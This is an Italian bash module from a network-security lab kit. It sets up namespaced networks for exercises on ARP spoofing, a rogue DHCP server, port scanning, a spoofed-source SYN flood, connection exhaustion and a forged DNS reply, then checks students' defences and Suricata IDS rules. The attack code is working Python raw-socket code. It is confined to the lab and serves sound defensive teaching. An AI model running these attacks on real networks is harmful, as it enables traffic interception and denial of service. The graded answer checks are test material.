# shellcheck shell=bash
# shellcheck disable=SC2034,SC2154,SC2153  # variabili condivise con prepara.sh e verifica.sh
# Modulo 22 — Sicurezza di rete. Lezione 1: attacchi allo strato 2 (ARP falsi, DHCP
# abusivo) e le difese sullo switch. Lezione 2: servizi esposti, SYN flood, una risposta
# DNS contraffatta. Lezione 3: un IDS (Suricata) che vede gli attacchi. Gli attacchi sono
# programmi del kit e girano solo dentro i namespace del lab.

VIVE_22_1=""
VIVE_22_2=""
VIVE_22_3="2"

# ---- La rete degli attacchi ------------------------------------------------------

# Lo switch sw (un ponte) con vittima, gateway e attaccante; nuovo è un portatile che
# chiede l'indirizzo con DHCP; gateway porta a internet (inet, il sito 203.0.113.80)
_mac22() { mac_da "$X" 22 "$1"; }

_rete22() {
    local x=10.$X.22 n
    nodo sw vittima attaccante nuovo
    router gateway inet
    ip -n sw link add br0 type bridge
    ip -n sw link set dev br0 up
    for n in vittima:10 gateway:1 attaccante:66 nuovo:99; do
        cavo sw "p-${n%%:*}" - "${n%%:*}" eth0 -
        ip -n sw link set dev "p-${n%%:*}" master br0
        ip -n "${n%%:*}" link set dev eth0 address "$(_mac22 "${n#*:}")"
    done
    ip -n vittima addr add "$x.10/24" dev eth0
    ip -n gateway addr add "$x.1/24" dev eth0
    ip -n attaccante addr add "$x.66/24" dev eth0
    ip -n vittima route add default via "$x.1"
    ip -n attaccante route add default via "$x.1"
    # nuovo ha un resolv.conf suo (come nel modulo 06): dhclient non tocca quello della VM
    mkdir -p /etc/netns/nuovo
    echo "# resolv.conf del namespace nuovo (lab di reti)" >/etc/netns/nuovo/resolv.conf
    cavo gateway inet 100.64.22.1/30 inet gateway 100.64.22.2/30
    ip -n gateway route add default via 100.64.22.2
    ip -n inet route add "$x.0/24" via 100.64.22.1
    ip -n inet addr add 203.0.113.80/32 dev lo
    ip netns exec gateway nft -f - <<EOF
table ip nat {
    chain dopo {
        type nat hook postrouting priority srcnat;
        oifname "inet" masquerade
    }
}
EOF
    _servizio20 inet 80
}

_script_rete22() {
    cat >dati/rete.sh <<EOF
#!/usr/bin/env bash
# La rete degli attacchi: lo switch sw (ponte br0, porte p-vittima, p-gateway,
# p-attaccante, p-nuovo), vittima 10.$X.22.10, gateway 10.$X.22.1, attaccante 10.$X.22.66,
# nuovo (senza indirizzo: lo chiede con DHCP); internet (inet) con il sito 203.0.113.80.
# Non è la tua parte: lancialo per primo dal tuo script, con  bash dati/rete.sh
. "$RADICE/lib/comune.sh"
for f in "$RADICE"/moduli/m[0-9][0-9].sh; do . "\$f"; done
X=$X
_rete22
EOF
    chmod +x dati/rete.sh
    cat >dati/attacco.sh <<EOF
#!/usr/bin/env bash
# Gli attacchi del kit, solo dentro i namespace del lab.
#   sudo bash dati/attacco.sh arp SECONDI      ARP falsi verso vittima e gateway
#   sudo bash dati/attacco.sh dhcp SECONDI     un server DHCP abusivo in attaccante
#   sudo bash dati/attacco.sh scansione IP     una scansione delle porte TCP da attaccante
#   sudo bash dati/attacco.sh syn IP PORTA SECONDI   un SYN flood con sorgenti false
. "$RADICE/lib/comune.sh"
for f in "$RADICE"/moduli/m[0-9][0-9].sh; do . "\$f"; done
X=$X
esiste_ns attaccante || { echo "Manca il namespace attaccante: gli attacchi si fanno solo nel lab." >&2; exit 1; }
case \${1:-} in
    arp) _attacco_arp22 "\${2:-10}" ;;
    dhcp) _dhcp_abusivo22; sleep "\${2:-30}"; _ferma_dhcp22 attaccante ;;
    scansione) _scansione22 "\$2" ;;
    syn) _inondazione22 "\$2" "\$3" "\${4:-10}" ;;
    *) sed -n '2,7p' "\$0"; exit 2 ;;
esac
EOF
    chmod +x dati/attacco.sh
}

# _attacco_arp22 SECONDI: attaccante dice a vittima di essere il gateway e al gateway
# di essere vittima (risposte ARP non richieste, cinque al secondo), e inoltra ciò che
# riceve, così la vittima non se ne accorge
_attacco_arp22() {
    in_ns attaccante sysctl -qw net.ipv4.ip_forward=1 net.ipv4.conf.all.send_redirects=0 net.ipv4.conf.eth0.send_redirects=0
    ip netns exec attaccante python3 -c '
import socket, struct, sys, time
x, durata, mio = sys.argv[1], float(sys.argv[2]), bytes.fromhex(sys.argv[3].replace(":", ""))
def ip(s): return socket.inet_aton(s)
def mac(s): return bytes.fromhex(s.replace(":", ""))
vit, gw = "10.%s.22.10" % x, "10.%s.22.1" % x
mvit, mgw = mac(sys.argv[4]), mac(sys.argv[5])
s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW); s.bind(("eth0", 0))
def risposta(a_mac, a_ip, finto_ip):
    arp = struct.pack("!HHBBH6s4s6s4s", 1, 0x0800, 6, 4, 2, mio, ip(finto_ip), a_mac, ip(a_ip))
    return a_mac + mio + b"\x08\x06" + arp
t0 = time.time()
while time.time() - t0 < durata:
    s.send(risposta(mvit, vit, gw)); s.send(risposta(mgw, gw, vit)); time.sleep(0.2)
' "$X" "$1" "$(_mac22 66)" "$(_mac22 10)" "$(_mac22 1)"
}

# Il DHCP: il server vero sul gateway (risponde con un secondo di ritardo, come un server
# lontano o carico), quello abusivo in attaccante (risponde subito: --no-ping, perché dnsmasq
# prima di offrire un indirizzo nuovo lo prova con un ping e aspetta fino a tre secondi)
_dhcp_vero22() {
    ip netns exec gateway dnsmasq --conf-file=/dev/null --port=0 --interface=eth0 --bind-interfaces \
        --dhcp-range="10.$X.22.100,10.$X.22.150,255.255.255.0,2m" --dhcp-option=3,"10.$X.22.1" \
        --dhcp-option=6,"10.$X.22.1" --dhcp-reply-delay=1 --dhcp-leasefile=/tmp/lab-reti-dhcp22-vero.leases \
        --pid-file=/run/lab-reti-dhcp22-gateway.pid 2>/dev/null
}
_dhcp_abusivo22() {
    ip netns exec attaccante dnsmasq --conf-file=/dev/null --port=0 --interface=eth0 --bind-interfaces --no-ping \
        --dhcp-range="10.$X.22.200,10.$X.22.250,255.255.255.0,2m" --dhcp-option=3,"10.$X.22.66" \
        --dhcp-option=6,"10.$X.22.66" --dhcp-leasefile=/tmp/lab-reti-dhcp22-finto.leases \
        --pid-file=/run/lab-reti-dhcp22-attaccante.pid 2>/dev/null
}
_ferma_dhcp22() { [[ -f /run/lab-reti-dhcp22-$1.pid ]] && kill "$(cat "/run/lab-reti-dhcp22-$1.pid")" 2>/dev/null; return 0; }

# _lease22: nuovo chiede un indirizzo; stampa «INDIRIZZO ROUTER», o niente
_lease22() {
    local f=/var/lib/dhclient/lab-reti-nuovo22.leases    # non in /tmp: SELinux non lascia scrivere dhclient lì (come nel modulo 06)
    : >"$f"
    ip -n nuovo addr flush dev eth0 2>/dev/null
    ip netns exec nuovo timeout 15 dhclient -1 -pf /run/lab-reti-nuovo22.pid -lf "$f" eth0 >/dev/null 2>&1
    ip netns exec nuovo dhclient -r -pf /run/lab-reti-nuovo22.pid -lf "$f" eth0 >/dev/null 2>&1
    awk '/fixed-address/ { a = $2 } /option routers/ { r = $3 } END { gsub(";", "", a); gsub(";", "", r); if (a) print a, r }' "$f"
}

variante_22_1() { ottetto; X=$C; }

prepara_22_1() {
    serve dhclient dhcp-client
    serve dnsmasq dnsmasq
    pulisci_rete
    _script_servizio20
    _script_rete22
    variante "La rete è 10.$X.22.0/24: vittima .10, gateway .1, attaccante .66; nuovo chiede l'indirizzo con DHCP." \
        "Gli indirizzi fisici (MAC): vittima $(_mac22 10), gateway $(_mac22 1), attaccante $(_mac22 66), nuovo $(_mac22 99)." \
        "Previsioni: la loro rete si accende con  sudo ./prepara.sh 22 1 --seme $VSEME --prova"
    if [[ ${PREPARA_OPZ:-} == --prova ]]; then
        _rete22
        _dhcp_vero22
        leggimi "Rete delle Previsioni accesa: sw, vittima, gateway (con il server DHCP vero), attaccante, nuovo, inet."
    fi
}

# I controlli dell'ARP (problema 1): l'attacco si ripete, i vicini restano veri
p_22_1_1() {
    lancia 1 || return
    local x=10.$X.22 n v g c pp
    for n in sw vittima gateway attaccante inet; do esiste_ns "$n" || { boccia "il namespace $n esiste" "non c'è"; return; }; done
    prova_raggiunge vittima 203.0.113.80 "il sito, prima dell'attacco"
    prova_raggiunge attaccante 203.0.113.80 "il sito (attaccante è anche un utente della rete)"
    cattura_avvia attaccante eth0 "$BASE/mitm.pcap" "ip and not host $x.66"
    ip netns exec vittima ping -q -i 0.2 -c 25 203.0.113.80 >/dev/null 2>&1 &
    pp=$!
    _attacco_arp22 5
    wait "$pp" 2>/dev/null
    cattura_ferma
    v=$(ip -n vittima neigh show "$x.1" | awk '{for (i = 1; i <= NF; i++) if ($i == "lladdr") print $(i + 1)}')
    g=$(ip -n gateway neigh show "$x.10" | awk '{for (i = 1; i <= NF; i++) if ($i == "lladdr") print $(i + 1)}')
    uguale "dopo l'attacco, per vittima il gateway ha ancora il suo indirizzo fisico" "$(_mac22 1)" "$v"
    uguale "e per il gateway vittima ha ancora il suo" "$(_mac22 10)" "$g"
    c=$(tcpdump -nn -r "$BASE/mitm.pcap" 2>/dev/null | grep -c "$x.10 > 203.0.113.80")
    uguale "durante l'attacco, nessun pacchetto di vittima passa da attaccante" 0 "$c"
    prova_raggiunge vittima 203.0.113.80 "il sito, dopo l'attacco"
    prova_raggiunge attaccante "$x.1" "il gateway, dopo l'attacco"
}

p_22_1_2() {
    lancia 2 || return
    local n i l ok=0 tot=0
    for n in sw nuovo gateway attaccante; do esiste_ns "$n" || { boccia "il namespace $n esiste" "non c'è"; return; }; done
    _ferma_dhcp22 gateway; _ferma_dhcp22 attaccante
    _dhcp_vero22
    _dhcp_abusivo22
    for i in 1 2 3; do
        l=$(_lease22)
        tot=$((tot + 1))
        [[ $l =~ ^10\.$X\.22\.(1[0-4][0-9]|150)\ 10\.$X\.22\.1$ ]] && ok=$((ok + 1))
        nota "richiesta $i: ${l:-nessuna risposta}"
    done
    _ferma_dhcp22 attaccante
    uguale "con il server abusivo acceso, tre richieste di nuovo prendono un indirizzo dal server vero, con il router vero" "3" "$ok"
}

# ---- Lezione 2: servizi esposti, SYN flood, una risposta DNS contraffatta -------------

variante_22_2() {
    ottetto; X=$C
    caso 60000; QID=$((C + 1024))
    caso 20000; QPORTA=$((C + 40000))
    caso 3; ATTL=$((86400 * (C + 1)))
}

# La DMZ: srv (192.0.2.10) e mon (192.0.2.30, il monitoraggio) sul ponte dmz del
# router gw; internet (inet) con attaccante (198.51.100.66) e il cliente cli (203.0.113.50)
_rete22b() {
    nodo srv mon attaccante cli
    router gw inet
    ip -n gw link add dmz type bridge
    ip -n gw addr add 192.0.2.1/24 dev dmz
    ip -n gw link set dev dmz up
    cavo gw p-srv - srv eth0 192.0.2.10/24
    cavo gw p-mon - mon eth0 192.0.2.30/24
    ip -n gw link set dev p-srv master dmz; ip -n gw link set dev p-mon master dmz
    ip -n srv route add default via 192.0.2.1; ip -n mon route add default via 192.0.2.1
    cavo gw inet 100.64.23.1/30 inet gw 100.64.23.2/30
    ip -n gw route add default via 100.64.23.2
    ip -n inet route add 192.0.2.0/24 via 100.64.23.1
    cavo inet lan1 198.51.100.1/24 attaccante eth0 198.51.100.66/24
    cavo inet lan2 203.0.113.1/24 cli eth0 203.0.113.50/24
    ip -n attaccante route add default via 198.51.100.1
    ip -n cli route add default via 203.0.113.1
    # inet fa il provider che non filtra le sorgenti false (niente BCP 38): nei namespace di
    # Rocky rp_filter vale 1 e scarterebbe i SYN del flood prima di srv
    in_ns inet sysctl -qw net.ipv4.conf.all.rp_filter=0 net.ipv4.conf.lan1.rp_filter=0
    # la configurazione di partenza di srv, quella da difendere
    in_ns srv sysctl -qw net.ipv4.tcp_syncookies=0 net.ipv4.tcp_max_syn_backlog=128
    _servizi22 tutti
}

# I servizi di srv: il sito sulla 443 (cinquanta clienti alla volta, coda di 64, e un
# minuto di attesa per chi apre e non chiede niente, come molti server veri), un
# finto SSH sulla 22, un finto Redis sulla 6379 (aperto a tutti, come per sbaglio:
# risponde a PING e a GET segreto), le metriche sulla 9100
IFS= read -r -d '' _PY_SRV22 <<'PYEOF'
import socket, threading, sys
redis_locale = len(sys.argv) > 1 and sys.argv[1] == "locale"
posti = threading.Semaphore(50)
def sito(k):
    with posti:
        try:
            k.settimeout(60); k.recv(4096)
            b = b"il sito di srv\n"
            k.sendall(b"HTTP/1.1 200 OK\r\nContent-Length: %d\r\nConnection: close\r\n\r\n" % len(b) + b)
        except OSError: pass
        k.close()
def ssh(k):
    try: k.sendall(b"SSH-2.0-lab\r\n")
    except OSError: pass
    k.close()
def redis(k):
    try:
        k.settimeout(5)
        for riga in k.makefile("rb"):
            c = riga.strip().upper()
            if c == b"PING": k.sendall(b"+PONG\r\n")
            elif c == b"GET SEGRETO": k.sendall(b"$12\r\nparola-di-db\r\n")
            else: k.sendall(b"-ERR\r\n")
    except OSError: pass
    k.close()
def metriche(k):
    try:
        k.settimeout(5); k.recv(4096)
        b = b"carico 0.42\n"
        k.sendall(b"HTTP/1.1 200 OK\r\nContent-Length: %d\r\nConnection: close\r\n\r\n" % len(b) + b)
    except OSError: pass
    k.close()
def ascolta(ind, porta, f, coda):
    s = socket.socket(); s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind((ind, porta)); s.listen(coda)
    while True:
        k, _ = s.accept(); threading.Thread(target=f, args=(k,), daemon=True).start()
for ind, porta, f, coda in (("0.0.0.0", 22, ssh, 16), ("127.0.0.1" if redis_locale else "0.0.0.0", 6379, redis, 16),
                            ("0.0.0.0", 9100, metriche, 16)):
    threading.Thread(target=ascolta, args=(ind, porta, f, coda), daemon=True).start()
ascolta("0.0.0.0", 443, sito, 64)
PYEOF

_servizi22() { # tutti|locale (Redis su tutti gli indirizzi, o solo su 127.0.0.1)
    ip netns exec srv setsid python3 -c "$_PY_SRV22" "$1" </dev/null >/dev/null 2>&1 &
    _attendi_porta srv 443
}

_script_rete22b() {
    cat >dati/rete.sh <<EOF
#!/usr/bin/env bash
# La DMZ: srv 192.0.2.10 e mon 192.0.2.30 dietro il router gw; su internet attaccante
# (198.51.100.66) e il cliente cli (203.0.113.50). srv ha i servizi del kit: il sito
# sulla 443, SSH sulla 22, Redis sulla 6379, le metriche sulla 9100.
# Non è la tua parte: lancialo per primo dal tuo script, con  bash dati/rete.sh
#   bash dati/rete.sh redis-locale    riaccende i servizi con Redis solo su 127.0.0.1
. "$RADICE/lib/comune.sh"
for f in "$RADICE"/moduli/m[0-9][0-9].sh; do . "\$f"; done
X=$X
if [[ \${1:-} == redis-locale ]]; then
    for p in \$(ip netns pids srv); do kill "\$p" 2>/dev/null; done; sleep 0.5; _servizi22 locale
else
    _rete22b
fi
EOF
    chmod +x dati/rete.sh
}

# _scansione22 IP: le porte TCP aperte (connessione completa) fra 1 e 1024, più 6379 e 9100
_scansione22() {
    ip netns exec attaccante python3 -c '
import socket, sys, concurrent.futures as cf
ip = sys.argv[1]
def prova(p):
    s = socket.socket(); s.settimeout(0.5)
    try: s.connect((ip, p)); return p
    except OSError: return None
    finally: s.close()
with cf.ThreadPoolExecutor(64) as e:
    print(" ".join(str(p) for p in sorted(x for x in e.map(prova, list(range(1, 1025)) + [6379, 9100]) if x)))
' "$1"
}

# _inondazione22 IP PORTA SECONDI: SYN con sorgenti false (198.18.0.0/15), duemila al
# secondo: abbastanza per tenere piena la coda dei SYN di un server, non tanti da riempire
# anche la tabella di conntrack di chi ha un firewall con stato
_inondazione22() {
    ip netns exec attaccante python3 -c '
import socket, struct, random, sys, time
ip, porta, durata = sys.argv[1], int(sys.argv[2]), float(sys.argv[3])
s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
d = socket.inet_aton(ip); t0 = time.time()
def cks(b):
    s = sum(struct.unpack("!%dH" % (len(b) // 2), b)); s = (s >> 16) + (s & 0xffff); s += s >> 16
    return (~s) & 0xffff
while time.time() - t0 < durata:
    time.sleep(0.1)
    for _ in range(200):
        o = struct.pack("!I", (198 << 24) | (18 << 16) | random.getrandbits(17))
        sp = random.randint(1024, 65535)
        tcp = struct.pack("!HHIIBBHHH", sp, porta, random.getrandbits(32), 0, 5 << 4, 2, 64240, 0, 0)
        c = cks(o + d + struct.pack("!BBH", 0, 6, len(tcp)) + tcp)
        tcp = tcp[:16] + struct.pack("!H", c) + tcp[18:]
        h = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 40, 0, 0, 64, 6, 0, o, d)
        s.sendto(h + tcp, (ip, 0))
' "$1" "$2" "$3"
}

# _esaurimento22 IP PORTA N SECONDI: attaccante apre N connessioni e le tiene ferme
_esaurimento22() {
    ip netns exec attaccante python3 -c '
import socket, sys, time
ip, porta, n, durata = sys.argv[1], int(sys.argv[2]), int(sys.argv[3]), float(sys.argv[4])
k = []
for _ in range(n):
    s = socket.socket(); s.settimeout(0.3)
    try: s.connect((ip, porta)); k.append(s)
    except OSError: s.close()
time.sleep(durata)
' "$@"
}

# La risposta DNS contraffatta del problema 3: una cattura costruita dal kit
_dns_falso22() {
    python3 -c '
import struct, sys
fn, x, qid, qp, attl = sys.argv[1], sys.argv[2], int(sys.argv[3]), int(sys.argv[4]), int(sys.argv[5])
def cks(b):
    if len(b) % 2: b += b"\0"
    s = sum(struct.unpack("!%dH" % (len(b) // 2), b)); s = (s >> 16) + (s & 0xffff); s += s >> 16
    return (~s) & 0xffff
def pacchetto(src, dst, sp, dp, dati):
    udp = struct.pack("!HHHH", sp, dp, 8 + len(dati), 0) + dati
    ip = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20 + len(udp), 7, 0, 64, 17, 0, bytes(map(int, src.split("."))), bytes(map(int, dst.split("."))))
    ip = ip[:10] + struct.pack("!H", cks(ip)) + ip[12:]
    return b"\x02\x00\x5e\x00\x00\x01" + b"\x02\x00\x5e\x00\x00\x02" + b"\x08\x00" + ip + udp
nome = b"".join(bytes([len(p)]) + p for p in b"banca.lab".split(b".")) + b"\0"
dom = nome + struct.pack("!HH", 1, 1)
def risposta(i, a, ttl):
    return struct.pack("!HHHHHH", i, 0x8180, 1, 1, 0, 0) + dom + b"\xc0\x0c" + struct.pack("!HHIH", 1, 1, ttl, 4) + bytes(map(int, a.split(".")))
c, r = "10.%s.22.10" % x, "10.%s.22.53" % x
pp = [(0.000, pacchetto(c, r, qp, 53, struct.pack("!HHHHHH", qid, 0x0100, 1, 0, 0, 0) + dom)),
      (0.002, pacchetto(r, c, 53, qp, risposta((qid + 1) & 0xffff, "198.51.100.66", attl))),
      (0.003, pacchetto(r, c, 53, qp, risposta(qid, "198.51.100.66", attl))),
      (0.021, pacchetto(r, c, 53, qp, risposta(qid, "203.0.113.80", 300)))]
f = open(fn, "wb"); f.write(struct.pack("<IHHiIII", 0xa1b2c3d4, 2, 4, 0, 0, 65535, 1))
for t, p in pp: f.write(struct.pack("<IIII", 1766300000, int(t * 1e6), len(p), len(p)) + p)
' "$1" "$X" "$QID" "$QPORTA" "$ATTL"
}

prepara_22_2() {
    pulisci_rete
    _script_servizio20
    _script_rete22    # per dati/attacco.sh
    _script_rete22b
    _dns_falso22 dati/dns.pcap
    variante "La DMZ è 192.0.2.0/24: srv .10, mon .30, gw .1. Su internet attaccante 198.51.100.66 e cli 203.0.113.50." \
        "Problema 3: la cattura è dati/dns.pcap (vittima 10.$X.22.10, il suo risolutore 10.$X.22.53)." \
        "Previsioni: la loro rete si accende con  sudo ./prepara.sh 22 2 --seme $VSEME --prova"
    [[ ${PREPARA_OPZ:-} == --prova ]] && _rete22b && leggimi "Rete delle Previsioni accesa: la DMZ con srv e i suoi servizi, internet con attaccante e cli."
    return 0
}

_porta_aperta22() { ip netns exec "$1" timeout 2 bash -c "exec 3<>/dev/tcp/$2/$3" 2>/dev/null; }

p_22_2_1() {
    lancia 1 || return
    local n o
    for n in srv mon gw attaccante cli; do esiste_ns "$n" || { boccia "il namespace $n esiste" "non c'è"; return; }; done
    ip netns pids srv | grep -q . || _servizi22 tutti
    o=$(_scansione22 192.0.2.10)
    uguale "la scansione da internet trova aperta solo la 443" 443 "$o"
    vero "mon raggiunge SSH (22)" _porta_aperta22 mon 192.0.2.10 22
    vero "mon raggiunge le metriche (9100)" _porta_aperta22 mon 192.0.2.10 9100
    falso "mon non raggiunge Redis (6379)" _porta_aperta22 mon 192.0.2.10 6379
    vero "cli raggiunge il sito (443)" _porta_aperta22 cli 192.0.2.10 443
    o=$(ip netns exec srv python3 -c 'import socket; s = socket.create_connection(("127.0.0.1", 6379), 2); s.sendall(b"PING\r\n"); print(s.recv(64).decode().strip())' 2>/dev/null)
    uguale "su srv, Redis risponde ancora a chi lo chiama da 127.0.0.1" "+PONG" "$o"
}

# _sito22: il cliente prova il sito tre volte; stampa quante volte ha risposto
_sito22() {
    local i ok=0
    for i in 1 2 3; do
        ip netns exec cli curl -s -m 3 --noproxy '*' http://192.0.2.10:443/ 2>/dev/null | grep -q '^il sito' && ok=$((ok + 1))
    done
    echo "$ok"
}

p_22_2_2() {
    lancia 2 || return
    local n pi pe
    for n in srv gw attaccante cli; do esiste_ns "$n" || { boccia "il namespace $n esiste" "non c'è"; return; }; done
    ip netns pids srv | grep -q . || _servizi22 tutti
    uguale "prima degli attacchi il sito risponde" 3 "$(_sito22)"
    _inondazione22 192.0.2.10 443 12 &
    pi=$!
    sleep 1
    uguale "durante un SYN flood con sorgenti false, il sito risponde al cliente" 3 "$(_sito22)"
    kill "$pi" 2>/dev/null; wait "$pi" 2>/dev/null
    _esaurimento22 192.0.2.10 443 300 20 &
    pe=$!
    sleep 5
    uguale "mentre attaccante tiene aperte trecento connessioni, il sito risponde al cliente" 3 "$(_sito22)"
    kill "$pe" 2>/dev/null; wait "$pe" 2>/dev/null
    return 0
}

p_22_2_3() {
    risposta indirizzo_usato 198.51.100.66
    risposta ttl_della_risposta_usata "$ATTL"
    risposta_h risposte_scartate d4735e3a265e16ee
    risposta_h combinazioni_da_indovinare 6c1ca4002509bc24
    risposta_h difesa 25bffde448a0f6c4
}

# ---- Lezione 3: un IDS che vede gli attacchi --------------------------------------------

variante_22_3() {
    ottetto; X=$C
    local -a g=("home soglia" "home redis" "home interfaccia" "redis soglia" "interfaccia soglia" "interfaccia redis")
    caso 6; GUASTI3=${g[$C]}
}

# Suricata in gw, sull'interfaccia verso internet (vede tutto ciò che entra nella DMZ),
# con le regole di un file e i registri in /run/lab-ids/NOME
_suricata22() { # FILE_REGOLE [HOME_NET] [INTERFACCIA]
    local d=/run/lab-ids
    mkdir -p "$d/log"
    [[ -f $d/suricata.pid ]] && kill "$(cat "$d/suricata.pid")" 2>/dev/null && sleep 2
    rm -f "$d/suricata.pid" "$d/log/eve.json" "$d/log/suricata.log"
    ip netns exec gw suricata -c /etc/suricata/suricata.yaml -S "$1" -l "$d/log" --af-packet="${3:-inet}" \
        --set "vars.address-groups.HOME_NET=[${2:-192.0.2.0/24}]" --pidfile "$d/suricata.pid" -D >/dev/null 2>&1 || return 1
    local k
    for k in $(seq 1 60); do
        # Suricata 6 scrive «engine started», la 7 «Engine started»
        grep -qi 'engine started' "$d/log/suricata.log" 2>/dev/null && return 0
        sleep 1
    done
    return 1
}
_ferma_suricata22() {
    local d=/run/lab-ids
    [[ -f $d/suricata.pid ]] && kill "$(cat "$d/suricata.pid")" 2>/dev/null
    sleep 3
    rm -f "$d/suricata.pid"
    return 0
}

# Le regole d'esempio delle Previsioni
_regole_esempio22() {
    # shellcheck disable=SC2016  # $EXTERNAL_NET e $HOME_NET sono variabili di Suricata
    printf '%s\n' 'alert http $EXTERNAL_NET any -> $HOME_NET any (msg:"lab: qualcuno chiede /admin"; http.uri; content:"/admin"; sid:999001; rev:1;)'
}

# Le regole e la configurazione documentate (problema 2), con i guasti dati. La
# configurazione è il file /run/lab-ids/ids.conf, che dati/ids.sh legge per accendere Suricata.
_regole22() { # [GUASTI]
    local gu=${1:-} n=20 p=6379
    [[ $gu == *soglia* ]] && n=5000
    [[ $gu == *redis* ]] && p=6380
    printf '%s\n' \
        "alert tcp \$EXTERNAL_NET any -> \$HOME_NET any (msg:\"lab: scansione delle porte\"; flags:S; detection_filter:track by_src, count $n, seconds 5; sid:1000001; rev:1;)" \
        "alert tcp \$EXTERNAL_NET any -> \$HOME_NET $p (msg:\"lab: Redis chiamato da fuori\"; flags:S; sid:1000002; rev:1;)" \
        "alert tcp any any -> \$HOME_NET 443 (msg:\"lab: SYN flood sul sito\"; flags:S; detection_filter:track by_dst, count 500, seconds 2; sid:1000003; rev:1;)"
}
_conf22() { # [GUASTI]
    local gu=${1:-} h=192.0.2.0/24 i=inet
    [[ $gu == *home* ]] && h=10.0.0.0/8
    [[ $gu == *interfaccia* ]] && i=lo
    printf '%s\n' "home_net=$h" "interfaccia=$i" "regole=/run/lab-ids/regole.rules"
}

_script_ids22() {
    cat >dati/ids.sh <<EOF
#!/usr/bin/env bash
# Suricata in gw, come lo accende il kit, con le impostazioni di /run/lab-ids/ids.conf
# (home_net, interfaccia, regole).   sudo bash dati/ids.sh accendi | spegni
. "$RADICE/lib/comune.sh"
for f in "$RADICE"/moduli/m[0-9][0-9].sh; do . "\$f"; done
c() { sed -n "s/^\$1=//p" /run/lab-ids/ids.conf; }
case \${1:-} in
    accendi) _suricata22 "\$(c regole)" "\$(c home_net)" "\$(c interfaccia)" && echo "Suricata acceso" || echo "Suricata non parte: guarda /run/lab-ids/log/suricata.log" ;;
    spegni) _ferma_suricata22 ;;
    *) sed -n '2,3p' "\$0"; exit 2 ;;
esac
EOF
    chmod +x dati/ids.sh
}

prepara_22_3() {
    serve suricata suricata
    pulisci_rete
    _ferma_suricata22
    _script_servizio20
    _script_rete22    # per dati/attacco.sh
    _script_rete22b
    _script_ids22
    mkdir -p /run/lab-ids
    _regole_esempio22 >dati/esempio.rules
    variante "La rete è la DMZ della lezione 2. Suricata gira in gw, sull'interfaccia inet." \
        "Previsioni: la loro rete si accende con  sudo ./prepara.sh 22 3 --seme $VSEME --prova" \
        "Problema 2: la rete del guasto si accende con  sudo ./prepara.sh 22 3 --seme $VSEME --guasto"
    case ${PREPARA_OPZ:-} in
        --prova)
            _rete22b
            _suricata22 "$L/dati/esempio.rules" && leggimi "Rete delle Previsioni accesa: la DMZ, con Suricata in gw e le regole di dati/esempio.rules." ;;
        --guasto)
            _rete22b
            _regole22 "$GUASTI3" >/run/lab-ids/regole.rules
            _conf22 "$GUASTI3" >/run/lab-ids/ids.conf
            bash dati/ids.sh accendi >/dev/null
            _alias_lab gw srv mon attaccante cli
            leggimi "Rete del problema 2 accesa: la DMZ, con il Suricata del collega (/run/lab-ids/ids.conf e /run/lab-ids/regole.rules)." ;;
    esac
    return 0
}

# Gli attacchi e il traffico normale, poi le allerte: «SID SORGENTE DESTINAZIONE:PORTA»
_prova_ids22() {
    local pi i
    for i in 1 2 3 4 5; do ip netns exec cli curl -s -m 3 --noproxy '*' http://192.0.2.10:443/ >/dev/null 2>&1; done
    for i in 1 2 3; do ip netns exec mon curl -s -m 3 --noproxy '*' http://192.0.2.10:9100/ >/dev/null 2>&1; done
    _scansione22 192.0.2.10 >/dev/null
    ip netns exec attaccante python3 -c 'import socket; s = socket.create_connection(("192.0.2.10", 6379), 2); s.sendall(b"GET segreto\r\n"); s.recv(64)' 2>/dev/null
    _inondazione22 192.0.2.10 443 2 &
    pi=$!
    wait "$pi" 2>/dev/null
    sleep 3
    _ferma_suricata22
    python3 -c '
import json, sys
for r in open(sys.argv[1]):
    try: e = json.loads(r)
    except ValueError: continue
    if e.get("event_type") == "alert":
        print(e["alert"]["signature_id"], e.get("src_ip"), "%s:%s" % (e.get("dest_ip"), e.get("dest_port")))
' /run/lab-ids/log/eve.json 2>/dev/null | sort -u
}

_controlli_ids22() {
    local a
    a=$(_prova_ids22)
    vero "allerta 1000001: la scansione, da attaccante" grep -q '^1000001 198\.51\.100\.66 ' <<<"$a"
    vero "allerta 1000002: Redis chiamato da attaccante" grep -q '^1000002 198\.51\.100\.66 192\.0\.2\.10:6379$' <<<"$a"
    vero "allerta 1000003: il SYN flood sul sito" grep -q '^1000003 .* 192\.0\.2\.10:443$' <<<"$a"
    falso "nessuna allerta per il traffico normale di cli e di mon" grep -qE ' (203\.0\.113\.50|192\.0\.2\.30) ' <<<"$a"
}

p_22_3_1() {
    command -v suricata >/dev/null || { boccia "c'è Suricata" "rilancia il provisioning: vagrant provision reti"; return; }
    local f=$L/regole.rules
    [[ -f $f ]] || { boccia "c'è regole.rules" "manca $f"; return; }
    vero "Suricata accetta le regole (prova senza accendere)" \
        suricata -T -c /etc/suricata/suricata.yaml -S "$f" -l /tmp --set "vars.address-groups.HOME_NET=[192.0.2.0/24]"
    pulisci_rete
    _rete22b
    _suricata22 "$f" || { boccia "Suricata si accende con le tue regole" "guarda /run/lab-ids/log/suricata.log"; return; }
    _controlli_ids22
    pulisci_rete
}

p_22_3_2() {
    local c
    c=$(leggi_risposta cause | tr ',' ' ' | tr -s ' ' '\n' | grep -v '^$' | sort | paste -sd' ' -)
    uguale "le due cause" "$(tr ' ' '\n' <<<"$GUASTI3" | sort | paste -sd' ' -)" "$c"
    uguale "riparata sul posto, non rifatta da capo" si "$(_alias_intatti gw srv mon attaccante cli)"
    esiste_ns gw || return
    local cf=/run/lab-ids/ids.conf
    bash "$L/dati/ids.sh" spegni >/dev/null
    _suricata22 "$(sed -n 's/^regole=//p' "$cf")" "$(sed -n 's/^home_net=//p' "$cf")" "$(sed -n 's/^interfaccia=//p' "$cf")" ||
        { boccia "Suricata si accende con la configurazione riparata" "guarda /run/lab-ids/log/suricata.log"; return; }
    _controlli_ids22
}
